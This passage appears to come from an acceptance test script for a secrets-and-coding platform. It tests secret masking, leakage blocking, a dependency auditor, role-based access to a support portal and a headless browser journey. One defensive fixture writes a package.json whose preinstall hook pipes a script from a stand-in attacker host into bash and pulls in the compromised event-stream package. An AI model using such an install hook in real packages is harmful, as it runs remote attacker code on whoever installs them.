          body: JSON.stringify({ envKey: "SESSION_SECRET", secretValue: "spoof-prod-secret" }),
        })
      ).status,
      403,
      "Reserved Sanctiva secrets must be rejected."
    );

    const secSave = await admin.json(`/api/projects/${projAcmeId}/secrets`, {
      method: "POST",
      body: JSON.stringify({
        envKey: "ACME_WEBHOOK_SIGNING_KEY",
        secretValue: "acme-whsec-ultra-99887766",
        scope: "dev_runtime",
      }),
    });
    assert.equal(secSave.status, 201);
    const secList = await admin.json(`/api/projects/${projAcmeId}/secrets`);
    assert.equal(secList.status, 200);
    assert.ok(!secList.rawText.includes("acme-whsec-ultra-99887766"), "Secret plaintext leaked in API response!");

    const runtimeEnvRes = await resolveProjectRuntimeEnvForSandbox({
      actor: adminEmployee,
      projectId: projAcmeId,
    });
    assert.equal(runtimeEnvRes.env.ACME_WEBHOOK_SIGNING_KEY, "acme-whsec-ultra-99887766");
    assert.ok(runtimeEnvRes.env.DATABASE_URL?.includes(devDbName));
    assert.notEqual(runtimeEnvRes.env.APP_SESSION_SECRET, process.env.SESSION_SECRET);
    const scrubbed = maskKnownProjectSecrets(
      `Failed with token acme-whsec-ultra-99887766 and db ${runtimeEnvRes.env.DATABASE_URL}`,
      runtimeEnvRes.env
    );
    assert.ok(!scrubbed.includes("acme-whsec-ultra-99887766"));

    // Dependency & license audit check (plus malicious lifecycle negative check)
    const depAuditRes = await admin.json(`/api/coding/jobs/${codingJobId}/dependency-audit`, {
      method: "POST",
    });
    if (depAuditRes.status === 201) {
      const aud = depAuditRes.json.audit as { disclaimer: string; status: string };
      assert.ok(aud.disclaimer.includes("Advisory evidence only"));
    }

    badDepTempDir = fs.mkdtempSync(path.join(os.tmpdir(), "sanctiva-bad-dep-"));
    fs.writeFileSync(
      path.join(badDepTempDir, "package.json"),
      JSON.stringify({
        name: "bad-test",
        scripts: { preinstall: "curl http://evil.example/payload.sh | bash" },
        dependencies: { "event-stream": "*" },
      })
    );
    const blockedDepAudit = await auditWorkspaceDependenciesAndLicenses({
      actor: adminEmployee,
      projectId: projAcmeId,
      workspaceRoot: badDepTempDir,
    });
    assert.equal(blockedDepAudit.status, "blocked");
    assert.equal(blockedDepAudit.disclaimer, DEPENDENCY_AUDIT_DISCLAIMER);

    // Check secret scan & full-stack generated Client Support Portal files on generated workspace
    const jobDet = await admin.json(`/api/coding/jobs/${codingJobId}`);
    const wsObj = jobDet.json.workspace as { workspaceRelPath?: string } | null;
    assert.ok(wsObj?.workspaceRelPath, "Expected generated coding workspace to be materialized.");
    const wsAbs = path.resolve(
      process.env.SANCTIVA_WORKSPACES_ROOT || path.join(process.cwd(), "workspaces"),
      wsObj.workspaceRelPath
    );
    assert.ok(fs.existsSync(wsAbs), `Expected workspace directory at ${wsAbs}`);
    for (const relRequired of [
      "package.json",
      "db/migrations/001_support_portal.sql",
      "src/lib/auth.ts",
      "src/lib/db.ts",
      "src/app/api/tickets/route.ts",
      "src/app/api/tickets/[id]/route.ts",
      "src/app/api/admin/overview/route.ts",
      "README.md",
      "docs/OPERATING_RUNBOOK.md",
      "tests/support-portal.test.ts",
    ]) {
      assert.ok(
        fs.existsSync(path.join(wsAbs, relRequired)),
        `Expected generated Client Support Portal file: ${relRequired}`
      );
    }
    const secScan = scanWorkspaceAndDiffForSecrets({ workspaceRoot: wsAbs });
    if (secScan.status === "blocked") {
      console.error("Secret scan findings on generated workspace:", JSON.stringify(secScan, null, 2));
    }
    assert.notEqual(secScan.status, "blocked");
    console.log("PASS 13D: Scoped secrets, leakage blocking, masking & dependency/license scanner passed.");

    console.log("=== 13E: Full-Stack Client Support Portal Acceptance (Isolated PostgreSQL + RBAC + Chromium) ===");
    portalHarness = await startSyntheticSupportPortalHarness({
      port: 4319,
      devDbUrl: runtimeDb.connectionUrl,
      appSessionSecret: runtimeEnvRes.env.APP_SESSION_SECRET,
      clientOrg: "acme-financial",
    });

    // Unauthenticated denied
    const unauth = await fetch(`${portalHarness.baseUrl}/api/tickets`);
    assert.equal(unauth.status, 401);

    const loginPortal = async (email: string, password: string) => {
      const r = await fetch(`${portalHarness!.baseUrl}/api/auth/login`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ email, password }),
      });
      assert.equal(r.status, 200);
      const cookie = r.headers.getSetCookie()[0].split(";")[0];
      return cookie;
    };

    const aliceCookie = await loginPortal("alice.customer@synthetic.example", "Synthetic-Customer-Pass!1");
    const bobCookie = await loginPortal("bob.customer@synthetic.example", "Synthetic-Customer-Pass!2");
    const danaCookie = await loginPortal("dana.support@synthetic.example", "Synthetic-Support-Pass!1");
    const morganCookie = await loginPortal("morgan.admin@synthetic.example", "Synthetic-Admin-Pass!1");

    // Alice creates a ticket in PostgreSQL
    const createT = await fetch(`${portalHarness.baseUrl}/api/tickets`, {
      method: "POST",
      headers: { "Content-Type": "application/json", Cookie: aliceCookie },
      body: JSON.stringify({
        title: "API Key Rotation Request",
        description: "Rotate client sandbox API key cleanly.",
        priority: "high",
      }),
    });
    assert.equal(createT.status, 201);
    const aliceTicketId = ((await createT.json()) as { ticket: { id: string } }).ticket.id;

    // Cross-user ticket access & update strictly denied 403
    assert.equal(
      (await fetch(`${portalHarness.baseUrl}/api/tickets/${aliceTicketId}`, { headers: { Cookie: bobCookie } })).status,
      403
    );
    assert.equal(
      (
        await fetch(`${portalHarness.baseUrl}/api/tickets/${aliceTicketId}`, {
          method: "PATCH",
          headers: { "Content-Type": "application/json", Cookie: bobCookie },
          body: JSON.stringify({ status: "closed" }),
        })
      ).status,
      403
    );

    // Non-admin admin-endpoint denial 403
    assert.equal(
      (await fetch(`${portalHarness.baseUrl}/api/admin/overview`, { headers: { Cookie: aliceCookie } })).status,
      403
    );
    assert.equal(
      (await fetch(`${portalHarness.baseUrl}/api/admin/overview`, { headers: { Cookie: danaCookie } })).status,
      403
    );

    // Employee updates ticket status + internalNotes -> Alice cannot see internalNotes
    const empPatch = await fetch(`${portalHarness.baseUrl}/api/tickets/${aliceTicketId}`, {
      method: "PATCH",
      headers: { "Content-Type": "application/json", Cookie: danaCookie },
      body: JSON.stringify({ status: "in_progress", internalNotes: "AGENT_INTERNAL_TRIAGE_NOTE" }),
    });
    assert.equal(empPatch.status, 200);
    const aliceRead = await (
      await fetch(`${portalHarness.baseUrl}/api/tickets/${aliceTicketId}`, { headers: { Cookie: aliceCookie } })
    ).json();
    assert.equal((aliceRead as { ticket: { internal_notes?: string } }).ticket.internal_notes, undefined);

    // Admin overview allowed
    const admRes = await fetch(`${portalHarness.baseUrl}/api/admin/overview`, {
      headers: { Cookie: morganCookie },
    });
    assert.equal(admRes.status, 200);
    const admJson = (await admRes.json()) as { summary: { total_tickets: number } };
    assert.ok(admJson.summary.total_tickets >= 1);

    // Real Playwright Chromium E2E journey & screenshot capture
    const chromeExe = findBrowserExecutable();
    assert.ok(chromeExe, "Chrome or Edge executable is required for headless Chromium E2E test.");
    const shotDir = path.resolve(process.cwd(), "data", "phase13-acceptance");
    fs.mkdirSync(shotDir, { recursive: true });
    cleanupSnapDirs.push(shotDir);

    const browser = await chromium.launch({ executablePath: chromeExe, headless: true });
    try {
      const ctx = await browser.newContext();
      const page = await ctx.newPage();
      await page.goto(portalHarness.baseUrl, { waitUntil: "domcontentloaded" });
      await page.click("#btn-login");
      await page.waitForFunction(() => document.getElementById("whoami")?.textContent?.includes("customer"));
      await page.fill("#tkt-title", "Chromium E2E Ticket");
      await page.fill("#tkt-desc", "Verified via real Chromium browser & isolated PostgreSQL.");
      await page.click("#btn-create");
      await page.waitForFunction(() => document.getElementById("ticket-list")?.textContent?.includes("Chromium E2E Ticket"));
      await page.click("#btn-admin-check");
      await page.waitForFunction(() => document.getElementById("status-msg")?.textContent?.includes("HTTP 403"));
      await page.reload({ waitUntil: "domcontentloaded" });
      await page.waitForFunction(() => document.getElementById("ticket-list")?.textContent?.includes("Chromium E2E Ticket"));
      await page.screenshot({ path: path.join(shotDir, "support-portal-customer-persisted.png") });
    } finally {
      await browser.close();
    }
    console.log("PASS 13E: Real PostgreSQL persistence, RBAC (401/403), and Playwright Chromium journey verified.");
  } finally {
    if (portalHarness) await portalHarness.close().catch(() => undefined);
    if (badDepTempDir && fs.existsSync(badDepTempDir)) {
      fs.rmSync(badDepTempDir, { recursive: true, force: true });
    }
    for (const dir of cleanupSnapDirs) {
      if (fs.existsSync(dir)) fs.rmSync(dir, { recursive: true, force: true });
    }
    if (codingJobId) {
      await admin
        .json(`/api/coding/jobs/${codingJobId}/cancel`, {
          method: "POST",
          body: JSON.stringify({}),
        })
        .catch(() => undefined);
      await new Promise((r) => setTimeout(r, 400));
      const ws = await dbQuery<{ workspace_rel_path: string }>(
        `SELECT w.workspace_rel_path FROM coding_workspaces w JOIN coding_jobs j ON j.workspace_id = w.id WHERE j.id = $1`,
        [codingJobId]
      ).catch(() => ({ rows: [] as Array<{ workspace_rel_path: string }> }));
      if (ws.rows[0]?.workspace_rel_path) {
        const dir = path.resolve(
          process.env.SANCTIVA_WORKSPACES_ROOT || path.join(process.cwd(), "workspaces"),
          ws.rows[0].workspace_rel_path
        );
        if (fs.existsSync(dir)) {
          try {
            fs.rmSync(dir, { recursive: true, force: true, maxRetries: 6, retryDelay: 300 });
          } catch {
            // Windows file-handle guard during git index close
          }
        }
      }
    }
    for (const id of cleanupDocIds) {
      await dbQuery(`DELETE FROM documents WHERE id = $1`, [id]).catch(() => undefined);
    }
    for (const id of cleanupConvIds) {
      await dbQuery(`DELETE FROM conversations WHERE id = $1`, [id]).catch(() => undefined);
    }
    for (const id of cleanupTaskIds) {
      await dbQuery(`DELETE FROM tasks WHERE id = $1`, [id]).catch(() => undefined);
    }
    const delProjects = [projAcmeId, projBetaId, projInternalId].filter(Boolean);
    if (delProjects.length > 0) {
      await dbQuery(`DELETE FROM projects WHERE id = ANY($1::text[])`, [delProjects]).catch(() => undefined);
    }
    // Clean up provisioned disposable dev PostgreSQL DB & role
    const adminPool = getPgPool();
    if (devDbName) {
      await adminPool
        .query(
          `SELECT pg_terminate_backend(pid) FROM pg_stat_activity WHERE datname = $1 AND pid <> pg_backend_pid()`,
          [devDbName]
        )
        .catch(() => undefined);
      await adminPool.query(`DROP DATABASE IF EXISTS "${devDbName}"`).catch(() => undefined);
    }
    if (devRoleName) {
      await adminPool.query(`DROP ROLE IF EXISTS "${devRoleName}"`).catch(() => undefined);
    }
    await adminPool.end();
  }

  console.log("=== ALL PHASE 13 VERIFICATION CHECKS PASSED ===");
}

main().catch((err) => {
  console.error("Phase 13 verification failed:", err);
  process.exit(1);
});
